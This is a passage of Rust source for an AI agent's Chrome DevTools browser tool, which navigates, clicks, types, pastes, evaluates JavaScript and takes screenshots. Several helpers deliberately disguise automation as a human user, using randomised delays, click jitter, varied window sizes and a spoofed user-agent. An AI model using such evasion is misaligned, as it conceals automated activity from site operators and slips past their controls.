use super::{
    AsyncTool, ToolContext,
    executor::utils::http::{SsrfPolicy, build_pinned_client, validate_public_url},
};
use anyhow::{Context, Result, bail};
use futures_util::{SinkExt, StreamExt};
use reqwest::Url;
use schemars::JsonSchema;
use scraper::{ElementRef, Html, Node, Selector};
use serde::Deserialize;
use std::collections::HashMap;
use std::fmt::Write as _;
use std::sync::atomic::{AtomicU64, Ordering};
use std::{
    path::PathBuf,
    sync::{Arc, OnceLock},
    time::Duration,
};
use tokio::{
    sync::Mutex,
    time::{Instant, sleep},
};
use tokio_tungstenite::{connect_async, tungstenite::Message};
use tracing::{debug, info, warn};

use crate::config::expand_tilde;
use crate::processes::{ProcessRegistry, SpawnOptions};

const DEFAULT_WAIT_SECS: u64 = 10;
/// How long to wait for a spawned CDP Chrome to become ready.
const CDP_START_TIMEOUT_SECS: u64 = 10;
const MAX_EXTRACT_ELEMENTS: usize = 200;
/// Max number of rendered lines for `snapshot` accessibility-tree output.
const MAX_AX_TREE_LINES: usize = 500;

/// Returns a pseudo-random duration in `[min_ms, max_ms]` milliseconds.
///
/// Uses the current system-time nanosecond component mixed with a golden-ratio
/// multiplier to produce a well-distributed value without requiring a `rand`
/// dependency. Sufficient for simulating human-like timing variation.
fn human_delay(min_ms: u64, max_ms: u64) -> Duration {
    let range = max_ms.saturating_sub(min_ms);
    if range == 0 {
        return Duration::from_millis(min_ms);
    }
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    // Mix with a large odd constant to spread the low bits.
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    let offset = seed % (range + 1);
    Duration::from_millis(min_ms + offset)
}

/// Returns a pseudo-random pixel offset in `[-max_px, +max_px]`.
///
/// Used to add small positional jitter so clicks don't always land on the
/// exact center pixel of an element (which is a strong bot fingerprint).
fn jitter_px(max_px: f64) -> f64 {
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    // Map to [-max_px, +max_px]
    let unit = (seed % 2001) as f64 / 1000.0; // [0, 2]
    (unit - 1.0) * max_px
}

/// Returns a randomized window size string from common desktop resolutions.
///
/// Avoids always launching with the same fixed viewport, which is a detectable
/// bot fingerprint.
fn random_window_size() -> &'static str {
    let sizes: [&str; 4] = ["1366,768", "1440,900", "1536,864", "1920,1080"];
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos() as u64)
        .unwrap_or(0);
    let seed = nanos
        .wrapping_mul(0x9E37_79B9_7F4A_7C15)
        .wrapping_add(nanos << 32);
    sizes[(seed % sizes.len() as u64) as usize]
}

/// A realistic modern Chrome user-agent string for Linux.
const REALISTIC_UA: &str = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

pub struct Tool;

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum BrowserAction {
    /// Navigate to a URL (optionally waiting for a CSS selector to appear).
    Goto,
    /// Extract visible text from the page or a specific CSS selector.
    Read,
    /// Capture highlighted text selection (or clean main article content if nothing is selected) from the active tab for conversation context.
    Capture,
    /// List open browser tabs (page targets) with their index, ID, title, and URL.
    Tabs,
    /// Click an element matching a CSS selector.
    Click,
    /// Type text into an input/textarea matching a CSS selector.
    Type,
    /// Paste large text (or a `source` such as `clipboard`, `workspace_snapshot`, or `workspace_snapshot_tree`) instantaneously into an input, textarea, or contenteditable element.
    Paste,
    /// Execute JavaScript in the page context and return its JSON result.
    Eval,
    /// Extract structured data (text, attributes, href) from elements matching a CSS selector, parsed server-side with the `scraper` crate.
    Extract,
    /// List visible interactive elements (inputs, buttons, links, etc.) with their attributes and suggested CSS selectors.
    Find,
    /// Capture a PNG screenshot of the current viewport (or element) to a file.
    Screenshot,
    /// Capture a compact, indented accessibility tree snapshot of the current page.
    Snapshot,
    /// Show current URL, title, and session status.
    Status,
    /// Close the active browser session and free resources.
    Close,
}

#[derive(Deserialize, JsonSchema, Clone, Copy, Debug, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum CaptureMode {
    /// Capture highlighted text selection if present; otherwise extract clean main article content.
    Auto,
    /// Capture only the currently highlighted text selection.
    Selection,
    /// Extract clean main article content (stripping navigation, headers, footers, and sidebars).
    Article,
    /// Capture the full visible page text.
    Full,
}

#[derive(Deserialize, JsonSchema)]
#[serde(rename_all = "snake_case")]
pub enum PasteSource {
    /// Read from the system clipboard (default when `text` is omitted).
    Clipboard,
    /// Generate a full `workspace_snapshot` in memory and paste it directly.
    WorkspaceSnapshot,
    /// Generate a `tree_only` `workspace_snapshot` in memory and paste it directly.
    WorkspaceSnapshotTree,
}

#[derive(Deserialize, JsonSchema)]
pub struct BrowserArgs {
    /// Action to perform.
    pub action: BrowserAction,
    /// Target URL (required for `goto`).
    #[serde(default)]
    pub url: Option<String>,
    /// CSS selector to target (used by `read`, `capture`, `click`, `type`, `paste`, `extract`, `screenshot`, or as wait condition in `goto`).
    #[serde(default)]
    pub selector: Option<String>,
    /// Text to type (required for `type`; optional for `paste`, which falls back to `source` when omitted).
    #[serde(default)]
    pub text: Option<String>,
    /// Source to read from for `paste` when `text` is omitted (`clipboard`, `workspace_snapshot`, or `workspace_snapshot_tree`; default: `clipboard`).
    #[serde(default)]
    pub source: Option<PasteSource>,
    /// Capture mode for `capture` (`auto`, `selection`, `article`, or `full`; default: `auto`).
    #[serde(default)]
    pub mode: Option<CaptureMode>,
    /// Optional tab index (0-based from `tabs`) or CDP target ID to target instead of the currently active tab.
    #[serde(default)]
    pub tab_id: Option<String>,
    /// Clear existing input before typing or pasting (default: true).
    #[serde(default = "default_true")]
    pub clear: bool,
    /// JavaScript snippet to execute (required for `eval`).
    #[serde(default)]
    pub script: Option<String>,
    /// Relative workspace path to save screenshot PNG (optional for `screenshot`; defaults to a temp file).
    #[serde(default)]
    pub path: Option<String>,
    /// When true (for `screenshot`), stage the captured PNG as an image attachment for the next prompt.
    #[serde(default)]
    pub attach: bool,
    /// When true (for `screenshot`), capture the full scrollable page beyond the viewport.
    #[serde(default)]
    pub full_page: bool,
    /// Max seconds to wait for `selector` to appear (default: 10).
    #[serde(default)]
    pub wait_secs: Option<u64>,
}

pub(crate) fn extract_screenshot_path(output: &str) -> Option<PathBuf> {
    let first_line = output.lines().next()?.trim();
    let (_, path_str) = first_line.split_once(" bytes) to ")?;
    let trimmed = path_str.trim();
    (!trimmed.is_empty()).then(|| PathBuf::from(trimmed))
}

fn default_true() -> bool {
    true
}

/// Locate a Chrome/Chromium binary to spawn a managed CDP instance.
///
/// Resolution order: `CHROME_BIN` env var, then the first match on `PATH`,
/// then a couple of common install directories.
fn find_chrome_binary() -> Option<PathBuf> {
    const NAMES: &[&str] = &[
        "google-chrome-stable",
        "google-chrome",
        "chromium",
        "chromium-browser",
    ];
    if let Ok(raw) = std::env::var("CHROME_BIN")
        && !raw.trim().is_empty()
    {
        let path = PathBuf::from(raw.trim());
        if path.is_file() {
            return Some(path);
        }
    }
    if let Some(path_var) = std::env::var_os("PATH") {
        for dir in std::env::split_paths(&path_var) {
            for name in NAMES {
                let candidate = dir.join(name);
                if candidate.is_file() {
                    return Some(candidate);
                }
            }
        }
    }
    for name in NAMES {
        for dir in ["/usr/bin", "/usr/local/bin"] {
            let candidate = PathBuf::from(dir).join(name);
            if candidate.is_file() {
                return Some(candidate);
            }
        }
    }
    None
}

/// Encode a string as a safe JavaScript string literal (double-quoted).
///
/// Uses JSON string escaping, which is a strict subset of valid JS string
/// literal syntax. This prevents injection when interpolating user-supplied
/// CSS selectors into `Runtime.evaluate` expressions.
fn js_str(s: &str) -> String {
    serde_json::to_string(s).expect("&str always serializes to JSON")
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct PageTarget {
    id: String,
    title: String,
    url: String,
    ws_url: String,
}

async fn list_page_targets(port: u16) -> Result<Vec<PageTarget>> {
    let targets_url = format!("http://127.0.0.1:{port}/json");
    let targets: Vec<serde_json::Value> = reqwest::get(&targets_url)
        .await
        .with_context(|| {
            format!(
                "Failed to query CDP targets at {targets_url}. \n\
                 Ensure Chrome is running with --remote-debugging-port={port}"
            )
        })?
        .json()
        .await
        .context("Failed to parse CDP target list")?;

    let pages = targets
        .into_iter()
        .filter(|t| t.get("type").and_then(|v| v.as_str()) == Some("page"))
        .filter_map(|t| {
            let ws_url = t.get("webSocketDebuggerUrl")?.as_str()?.to_string();
            let id = t
                .get("id")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let title = t
                .get("title")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let url = t
                .get("url")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            Some(PageTarget {
                id,
                title,
                url,
                ws_url,
            })
        })
        .collect();

    Ok(pages)
}

fn resolve_page_target<'a>(
    pages: &'a [PageTarget],
    tab_selector: Option<&str>,
) -> Result<&'a PageTarget> {
    if pages.is_empty() {
        bail!("No 'page' target found in CDP target list. Is a tab open?");
    }
    let Some(raw) = tab_selector.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(&pages[0]);
    };
    if let Ok(idx) = raw.parse::<usize>() {
        return pages.get(idx).ok_or_else(|| {
            anyhow::anyhow!(
                "Tab index {idx} is out of range (found {} open tab(s)). Use browser:tabs to list them.",
                pages.len()
            )
        });
    }
    pages
        .iter()
        .find(|p| p.id == raw || p.id.starts_with(raw))
        .ok_or_else(|| {
            anyhow::anyhow!(
                "No open tab matching id '{raw}'. Use browser:tabs to list available tabs."
            )
        })
}

/// Drives Chrome over the Chrome DevTools Protocol (CDP).
///
/// Either attaches to an already-running Chrome (started with
/// `--remote-debugging-port=<port>`), or — when nothing is listening on that
/// port — spawns a visible Chrome instance as a background job through the
/// [`ProcessRegistry`]. Only the managed instance is stopped by
/// [`CdpSession::close`]; the user's own browser is never killed.
struct CdpSession {
    ws: Mutex<
        tokio_tungstenite::WebSocketStream<
            tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>,
        >,
    >,
    next_id: AtomicU64,
    target_id: String,
    /// Id of the background job for the Chrome instance Archon spawned
    /// itself (`None` when attached to a user-launched browser).
    managed_job: std::sync::Mutex<Option<String>>,
}

impl CdpSession {
    /// Connect to a specific CDP page target via WebSocket.
    async fn connect_target(target: &PageTarget) -> Result<Self> {
        info!("Connecting to CDP WebSocket: {}", target.ws_url);
        let (ws, _response) = connect_async(target.ws_url.clone())
            .await
            .with_context(|| format!("WebSocket connection to CDP failed at {}", target.ws_url))?;

        let session = Self {
            ws: Mutex::new(ws),
            next_id: AtomicU64::new(1),
            target_id: target.id.clone(),
            managed_job: std::sync::Mutex::new(None),
        };

        // Enable the CDP domains we need.
        session
            .send_cmd("Page.enable", serde_json::json!({}))
            .await?;
        session
            .send_cmd("Runtime.enable", serde_json::json!({}))
            .await?;
        session
            .send_cmd("DOM.enable", serde_json::json!({}))
            .await?;

        info!(
            "CDP session connected to target '{}' and domains enabled",
            target.id
        );
        Ok(session)
    }

    /// Discover the active page target on `localhost:{port}` and connect via WebSocket.
    async fn connect(port: u16) -> Result<Self> {
        let pages = list_page_targets(port).await?;
        let target = resolve_page_target(&pages, None)?;
        Self::connect_target(target).await
    }

    fn set_managed_job(&self, job_id: Option<String>) {
        if let Ok(mut guard) = self.managed_job.lock() {
            *guard = job_id;
        }
    }

    fn take_managed_job(&self) -> Option<String> {
        self.managed_job.lock().ok().and_then(|mut g| g.take())
    }

    /// Send a CDP command and wait for the matching response by `id`.
    async fn send_cmd(&self, method: &str, params: serde_json::Value) -> Result<serde_json::Value> {
        let id = self.next_id.fetch_add(1, Ordering::Relaxed);
        let msg = serde_json::json!({
            "id": id,
            "method": method,
            "params": params,
        });

        let mut ws = self.ws.lock().await;
        ws.send(Message::text(msg.to_string()))
            .await
            .with_context(|| format!("Failed to send CDP command {method}"))?;

        // Read frames until we get the response with our id.
        loop {
            let frame = ws
                .next()
                .await
                .ok_or_else(|| anyhow::anyhow!("WebSocket connection closed"))?
                .with_context(|| format!("WebSocket error during {method}"))?;

            let text = frame
                .to_text()
                .with_context(|| format!("CDP response to {method} was not text"))?;
            let json: serde_json::Value =
                serde_json::from_str(text).context("Failed to parse CDP response")?;

            if json.get("id").and_then(|v| v.as_u64()) == Some(id) {
                if let Some(error) = json.get("error") {
                    bail!("CDP error in {method}: {error}");
                }
                return Ok(json
                    .get("result")
                    .cloned()
                    .unwrap_or(serde_json::Value::Null));
            }
            // Event or unrelated response — skip
        }
    }

    /// Evaluate a JavaScript expression and return the result value.
    async fn evaluate_raw(&self, expression: &str) -> Result<serde_json::Value> {
        let result = self
            .send_cmd(
                "Runtime.evaluate",
                serde_json::json!({
                    "expression": expression,
                    "returnByValue": true,
                }),
            )
            .await?;

        if let Some(exception) = result.get("exceptionDetails") {
            let desc = exception
                .pointer("/exception/description")
                .and_then(|d| d.as_str())
                .unwrap_or("unknown JS error");
            bail!("JS evaluation failed: {desc}");
        }

        Ok(result
            .pointer("/result/value")
            .cloned()
            .unwrap_or(serde_json::Value::Null))
    }

    fn label(&self) -> String {
        match self.managed_job.lock().ok().and_then(|g| g.clone()) {
            Some(job_id) => format!("CDP (managed, job {job_id})"),
            None => "CDP (attached)".into(),
        }
    }

    async fn goto(&self, url: &str) -> Result<()> {
        self.send_cmd("Page.navigate", serde_json::json!({"url": url}))
            .await?;
        // Poll document.readyState until the page is fully loaded.
        let deadline = Instant::now() + Duration::from_secs(30);
        loop {
            let state = self.evaluate_raw("document.readyState").await?;
            if state.as_str() == Some("complete") {
                // Human-like settle delay: a real user doesn't act the instant
                // the spinner disappears. Randomize 300–800 ms so consecutive
                // navigations don't produce an identical cadence.
                let settle = human_delay(300, 800);
                debug!("goto: page loaded, settling for {} ms", settle.as_millis());
                sleep(settle).await;
                return Ok(());
            }
            if Instant::now() > deadline {
                bail!("Timed out waiting for page to load: {url}");
            }
            sleep(Duration::from_millis(100)).await;
        }
    }

    /// List the first `limit` visible interactive elements with their attributes
    /// and a suggested CSS selector. Used for diagnostics and the `find` action.
    async fn list_interactive_elements(&self, limit: usize) -> Result<Vec<serde_json::Value>> {
        // NOTE: JS object braces are escaped as {{ }} for Rust's format! macro.
        let expr = format!(
            r#"Array.from(document.querySelectorAll(
                'input, textarea, select, button, a[href], [role="button"], [role="link"], [role="combobox"], [contenteditable="true"]'
            ))
            .filter(el => {{
                const r = el.getBoundingClientRect();
                return r.width > 0 && r.height > 0;
            }})
            .slice(0, {limit})
            .map(el => ({{
                tag: el.tagName.toLowerCase(),
                id: el.id || '',
                name: el.name || '',
                type: el.type || '',
                role: el.getAttribute('role') || '',
                placeholder: el.placeholder || '',
                label: (el.labels && el.labels[0] && el.labels[0].textContent) || '',
                href: el.tagName === 'A' ? (el.getAttribute('href') || '').slice(0, 100) : '',
                text: (el.textContent || el.value || '').trim().slice(0, 60),
                suggested_selector: el.id ? '#' + el.id :
                    (el.name ? el.tagName.toLowerCase() + '[name="' + el.name + '"]' :
                        el.tagName.toLowerCase() === 'a' ? 'a[href="' + (el.getAttribute('href') || '') + '"]' :
                            el.tagName.toLowerCase() + (el.type ? '[type="' + el.type + '"]' : ''))
            }}))"#
        );
        let val = self.evaluate_raw(&expr).await?;
        match val {
            serde_json::Value::Array(items) => Ok(items),
            other => {
                // `evaluate_raw` may return a JSON-encoded array as a string
                // (when the result isn't natively serializable).
                if let Some(s) = other.as_str()
                    && let Ok(parsed) = serde_json::from_str::<Vec<serde_json::Value>>(s)
                {
                    return Ok(parsed);
                }
                Ok(vec![])
            }
        }
    }

    async fn wait_for_selector(&self, sel: &str, timeout: Duration) -> Result<()> {
        // Tri-state probe: `found`, `missing` (valid selector, nothing yet — may
        // render late, so keep waiting), or `invalid` (the selector itself is not
        // parseable and can never match, so fail fast). Catching the throw in-page
        // lets us tell the two failure modes apart and attach a useful diagnostic
        // to both, instead of surfacing a raw CDP `SyntaxError`.
        let escaped = js_str(sel);
        let expr = format!(
            r#"(() => {{
                try {{
                    return {{kind: document.querySelector({escaped}) !== null ? 'found' : 'missing'}};
                }} catch (e) {{
                    return {{kind: 'invalid', detail: String(e)}};
                }}
            }})()"#
        );
        let deadline = Instant::now() + timeout;
        loop {
            let probe = self.evaluate_raw(&expr).await?;
            match probe
                .get("kind")
                .and_then(|v| v.as_str())
                .unwrap_or("missing")
            {
                "found" => return Ok(()),
                "invalid" => {
                    let detail = probe.get("detail").and_then(|v| v.as_str());
                    return Err(self.selector_error(sel, true, detail, None).await);
                }
                // 'missing' (or unexpected) — the element may render late; wait.
                _ => {
                    if Instant::now() > deadline {
                        return Err(self
                            .selector_error(sel, false, None, Some(timeout.as_secs()))
                            .await);
                    }
                    sleep(Duration::from_millis(200)).await;
                }
            }
        }
    }

    /// Build a diagnostic `Error` for a failed selector lookup, appending a
    /// bounded, best-effort menu of visible interactive elements so the caller
    /// can self-correct. Enumeration failure never masks the real problem: the
    /// menu degrades to a note while the original message is preserved.
    async fn selector_error(
        &self,
        sel: &str,
        invalid: bool,
        detail: Option<&str>,
        waited_secs: Option<u64>,
    ) -> anyhow::Error {
        let elements = match self.list_interactive_elements(15).await {
            Ok(list) => Some(list),
            Err(e) => {
                warn!("failed to enumerate elements for selector diagnostics: {e}");
                None
            }
        };
        anyhow::anyhow!(format_selector_error(
            sel,
            invalid,
            detail,
            waited_secs,
            elements.as_deref()
        ))
    }

    async fn read_selector_text(&self, sel: &str, timeout: Duration) -> Result<String> {
        self.wait_for_selector(sel, timeout).await?;
        let escaped = js_str(sel);
        let expr = format!("document.querySelector({escaped})?.textContent ?? ''");
        let val = self.evaluate_raw(&expr).await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_page_text(&self) -> Result<String> {
        let val = self.evaluate_raw("document.body?.innerText ?? ''").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn read_selection(&self) -> Result<String> {
        let val = self
            .evaluate_raw("window.getSelection()?.toString() ?? ''")
            .await?;
        Ok(val.as_str().unwrap_or("").trim().to_string())
    }

    async fn get_outer_html(&self) -> Result<String> {
        let val = self
            .evaluate_raw("document.documentElement.outerHTML")
            .await?;
        val.as_str()
            .map(str::to_owned)
            .ok_or_else(|| anyhow::anyhow!("document outerHTML was not a string"))
    }

    async fn click(&self, sel: &str, timeout: Duration) -> Result<()> {
        // Resolve the element first so an invalid selector or a missing one
        // surfaces the same self-correcting diagnostic as `type`/`read`.
        self.wait_for_selector(sel, timeout).await?;

        // Scroll into view, then read the post-scroll center point to click.
        let escaped = js_str(sel);
        let expr = format!(
            r#"(() => {{
                const el = document.querySelector({escaped});
                if (!el) return null;
                el.scrollIntoView({{block:'center'}});
                const r = el.getBoundingClientRect();
                return {{x: r.x + r.width/2, y: r.y + r.height/2, w: r.width, h: r.height}};
            }})()"#
        );
        let coords = self.evaluate_raw(&expr).await?;
        let x = coords
            .get("x")
            .and_then(|v| v.as_f64())
            .ok_or_else(|| anyhow::anyhow!("Element '{sel}' is no longer available to click"))?;
        let y = coords
            .get("y")
            .and_then(|v| v.as_f64())
            .ok_or_else(|| anyhow::anyhow!("Element '{sel}' is no longer available to click"))?;
        let w = coords.get("w").and_then(|v| v.as_f64()).unwrap_or(0.0);
        let h = coords.get("h").and_then(|v| v.as_f64()).unwrap_or(0.0);

        // Add small positional jitter so we don't always hit the exact center,
        // but clamp it to stay within the element bounds (leave 1 px margin).
        let max_jitter = (f64::min(w, h) / 2.0 - 1.0).max(0.0);
        let jx = jitter_px(max_jitter);
        let jy = jitter_px(max_jitter);
        let cx = x + jx;
        let cy = y + jy;

        // Simulate cursor movement to the target before clicking.
        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseMoved", "x": cx, "y": cy,
                "button": "none", "clickCount": 0
            }),
        )
        .await?;

        // Brief pause between cursor arrival and press (human micro-hesitation).
        sleep(human_delay(30, 80)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mousePressed", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Randomized press duration (50-150 ms) instead of instant release.
        sleep(human_delay(50, 150)).await;

        self.send_cmd(
            "Input.dispatchMouseEvent",
            serde_json::json!({
                "type": "mouseReleased", "x": cx, "y": cy,
                "button": "left", "clickCount": 1
            }),
        )
        .await?;

        // Wait for any navigation triggered by the click to settle.
        // Give the browser a moment to start the transition, then poll
        // document.readyState until the new page is fully loaded.
        sleep(Duration::from_millis(150)).await;
        let deadline = Instant::now() + Duration::from_secs(15);
        loop {
            let state = self.evaluate_raw("document.readyState").await?;
            if state.as_str() == Some("complete") {
                return Ok(());
            }
            if Instant::now() > deadline {
                // Not necessarily an error — the click may not have
                // triggered a full navigation. Return Ok regardless.
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }
    }

    async fn type_text(&self, sel: &str, text: &str, clear: bool, timeout: Duration) -> Result<()> {
        self.wait_for_selector(sel, timeout).await?;
        let escaped = js_str(sel);

        // Focus the element.
        self.evaluate_raw(&format!("document.querySelector({escaped})?.focus()"))
            .await?;

        // Clear if requested.
        if clear {
            self.evaluate_raw(&format!(
                r#"(() => {{
                    const el = document.querySelector({escaped});
                    if (el) {{ el.value = ''; el.dispatchEvent(new Event('input', {{bubbles:true}})); }}
                }})()"#
            ))
            .await?;
        }

        // Insert text via CDP Input domain with human-like pacing.
        // Short text (≤200 chars): per-character with 30-120 ms gaps.
        // Long text (>200 chars): word-chunked with 80-200 ms gaps to
        // keep total time reasonable while still looking organic.
        if text.len() <= 200 {
            for ch in text.chars() {
                self.send_cmd(
                    "Input.insertText",
                    serde_json::json!({"text": ch.to_string()}),
                )
                .await?;
                sleep(human_delay(30, 120)).await;
            }
        } else {
            // Word-chunked: split on spaces, insert each word + trailing space.
            let words = text.split_inclusive(' ');
            for word in words {
                self.send_cmd("Input.insertText", serde_json::json!({"text": word}))
                    .await?;
                sleep(human_delay(80, 200)).await;
            }
        }
        Ok(())
    }

    /// Paste text into an input, textarea, or contenteditable element by
    /// setting the value directly (bypassing per-keystroke insertion), so
    /// large payloads are inserted instantaneously.
    ///
    /// Returns `true` when the target was a contenteditable element: rich
    /// editors track their own internal state and may ignore or revert the
    /// programmatic change, so the caller should temper the confirmation.
    async fn paste_text(
        &self,
        sel: &str,
        text: &str,
        clear: bool,
        timeout: Duration,
    ) -> Result<bool> {
        self.wait_for_selector(sel, timeout).await?;
        let escaped_sel = js_str(sel);
        let escaped_text = js_str(text);
        let clear_flag = if clear { "true" } else { "false" };

        let expr = format!(
            r#"(() => {{
                const el = document.querySelector({escaped_sel});
                if (!el) return false;
                el.focus();
                const text = {escaped_text};
                const clear = {clear_flag};

                if (el instanceof HTMLInputElement || el instanceof HTMLTextAreaElement) {{
                    const proto = el instanceof HTMLTextAreaElement
                        ? window.HTMLTextAreaElement.prototype
                        : window.HTMLInputElement.prototype;
                    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
                    const next = clear ? text : (el.value + text);
                    if (setter) {{
                        setter.call(el, next);
                    }} else {{
                        el.value = next;
                    }}
                    el.dispatchEvent(new Event('input', {{ bubbles: true }}));
                    el.dispatchEvent(new Event('change', {{ bubbles: true }}));
                    return 'input';
                }}

                if (el.isContentEditable) {{
                    if (clear) {{
                        el.textContent = text;
                    }} else {{
                        const span = document.createElement('span');
                        span.textContent = text;
                        el.appendChild(span);
                    }}
                    el.dispatchEvent(new InputEvent('input', {{
                        bubbles: true,
                        inputType: 'insertText',
                        data: text,
                    }}));
                    return 'contenteditable';
                }}

                return false;
            }})()"#
        );

        match self.evaluate_raw(&expr).await?.as_str() {
            Some("input") => Ok(false),
            Some("contenteditable") => Ok(true),
            _ => bail!("Element '{sel}' is not an input, textarea, or contenteditable element"),
        }
    }

    async fn evaluate(&self, script: &str) -> Result<serde_json::Value> {
        // `Runtime.evaluate` runs in the global scope where `return` is a
        // SyntaxError. If the script uses top-level `return`, wrap it in an IIFE.
        let expr = if has_return_statement(script) {
            format!("(() => {{ {script} }})()")
        } else {
            script.to_string()
        };
        self.evaluate_raw(&expr).await
    }

    async fn screenshot(&self, sel: Option<&str>, full_page: bool) -> Result<Vec<u8>> {
        let params = if let Some(s) = sel {
            let escaped = js_str(s);
            let box_expr = format!(
                r#"(() => {{
                    const el = document.querySelector({escaped});
                    if (!el) return null;
                    el.scrollIntoView();
                    const r = el.getBoundingClientRect();
                    return {{x:r.x, y:r.y, width:r.width, height:r.height}};
                }})()"#
            );
            let rect = self.evaluate_raw(&box_expr).await?;
            serde_json::json!({
                "format": "png",
                "clip": {
                    "x": rect.get("x").cloned().unwrap_or(serde_json::json!(0)),
                    "y": rect.get("y").cloned().unwrap_or(serde_json::json!(0)),
                    "width": rect.get("width").cloned().unwrap_or(serde_json::json!(1440)),
                    "height": rect.get("height").cloned().unwrap_or(serde_json::json!(900)),
                    "scale": 1
                }
            })
        } else if full_page {
            serde_json::json!({"format": "png", "captureBeyondViewport": true})
        } else {
            serde_json::json!({"format": "png"})
        };

        let result = self.send_cmd("Page.captureScreenshot", params).await?;
        let b64 = result
            .get("data")
            .and_then(|d| d.as_str())
            .context("CDP screenshot response had no 'data' field")?;
        use base64::Engine;
        base64::engine::general_purpose::STANDARD
            .decode(b64)
            .context("Failed to decode CDP screenshot base64")
    }

    async fn snapshot_ax_tree(&self) -> Result<String> {
        self.send_cmd("Accessibility.enable", serde_json::json!({}))
            .await?;

        let res = async {
            let frame_tree = self
                .send_cmd("Page.getFrameTree", serde_json::json!({}))
                .await?;
            let frame_id = frame_tree
                .pointer("/frameTree/frame/id")
                .and_then(|v| v.as_str());

            let params = match frame_id {
                Some(id) => serde_json::json!({ "frameId": id }),
                None => serde_json::json!({}),
            };
            self.send_cmd("Accessibility.getFullAXTree", params).await
        }
        .await;

        let _ = self
            .send_cmd("Accessibility.disable", serde_json::json!({}))
            .await;

        let tree = res?;
        let nodes = tree
            .get("nodes")
            .and_then(|v| v.as_array())
            .context("CDP Accessibility.getFullAXTree response had no 'nodes' array")?;

        Ok(format_ax_tree(nodes))
    }

    async fn current_url(&self) -> Result<String> {
        let val = self.evaluate_raw("location.href").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn title(&self) -> Result<String> {
        let val = self.evaluate_raw("document.title").await?;
        Ok(val.as_str().unwrap_or("").to_string())
    }

    async fn is_alive(&self) -> bool {
        self.evaluate_raw("'alive'").await.is_ok()
    }

    async fn close(&self) -> Result<()> {
        if let Some(job_id) = self.take_managed_job() {
            // Archon owns this Chrome instance — stop it with the session.
            match ProcessRegistry::global().kill(&job_id).await {
                Ok(msg) => debug!("Stopped managed CDP Chrome: {msg}"),
                Err(e) => debug!("Failed to stop managed CDP Chrome job {job_id}: {e}"),
            }
        } else {
            // Attached to the user's own browser — never kill it. The
            // WebSocket connection closes when the CdpSession is dropped.
            debug!("CDP session closed (Chrome left running)");
        }
        Ok(())
    }
}

pub struct BrowserRegistry {
    session: Mutex<Option<Arc<CdpSession>>>,
}

impl BrowserRegistry {
    pub fn global() -> Arc<Self> {
        static INSTANCE: OnceLock<Arc<BrowserRegistry>> = OnceLock::new();
        INSTANCE
            .get_or_init(|| {
                Arc::new(Self {
                    session: Mutex::new(None),
                })
            })
            .clone()
    }

    /// `true` if a CDP endpoint is already serving on `port`.
    async fn cdp_reachable(port: u16) -> bool {
        reqwest::get(format!("http://127.0.0.1:{port}/json"))
            .await
            .is_ok_and(|r| r.status().is_success())
    }

    /// Wait for a freshly spawned Chrome to expose its CDP endpoint on `port`.
    /// Bails early if the Chrome job exited before it was ready.
    async fn wait_for_cdp_ready(port: u16, job_id: &str) -> Result<()> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_millis(500))
            .build()?;
        let url = format!("http://127.0.0.1:{port}/json");
        let deadline = Instant::now() + Duration::from_secs(CDP_START_TIMEOUT_SECS);
        let reg = ProcessRegistry::global();

        while Instant::now() < deadline {
            let job_finished = reg
                .list()
                .await
                .into_iter()
                .find(|j| j.id == job_id)
                .is_some_and(|j| j.finished);
            if job_finished {
                let out = reg.output(job_id, 20).await.unwrap_or_default();
                bail!(
                    "Managed Chrome exited before its CDP endpoint was ready (job {job_id}).\n{out}"
                );
            }
            if let Ok(resp) = client.get(&url).send().await
                && resp.status().is_success()
            {
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }

        let out = reg.output(job_id, 20).await.unwrap_or_default();
        bail!("Timed out waiting for managed Chrome to serve CDP at {url}\n{out}");
    }

    /// Connect to Chrome over CDP on `port`.
    ///
    /// Attaches if a Chrome with remote debugging is already listening;
    /// otherwise spawns a visible Chrome instance as a background job (via
    /// [`ProcessRegistry::start_with`]) and attaches once it is ready.
    async fn connect_cdp(port: u16, profile_dir: &str) -> Result<Arc<CdpSession>> {
        // Fast path: attach to an already-running Chrome.
        if Self::cdp_reachable(port).await {
            return Ok(Arc::new(CdpSession::connect(port).await?));
        }

        let chrome_bin = find_chrome_binary().with_context(|| {
            format!(
                "Nothing is listening on CDP port {port} and no Chrome/Chromium binary was found. \n\
                 Install one (e.g. google-chrome-stable), set CHROME_BIN, or start Chrome manually \n\
                 with --remote-debugging-port={port}"
            )
        })?;

        let profile = expand_tilde(profile_dir);
        std::fs::create_dir_all(&profile).with_context(|| {
            format!(
                "Failed to create CDP profile directory {}",
                profile.display()
            )
        })?;

        let args: Vec<String> = vec![
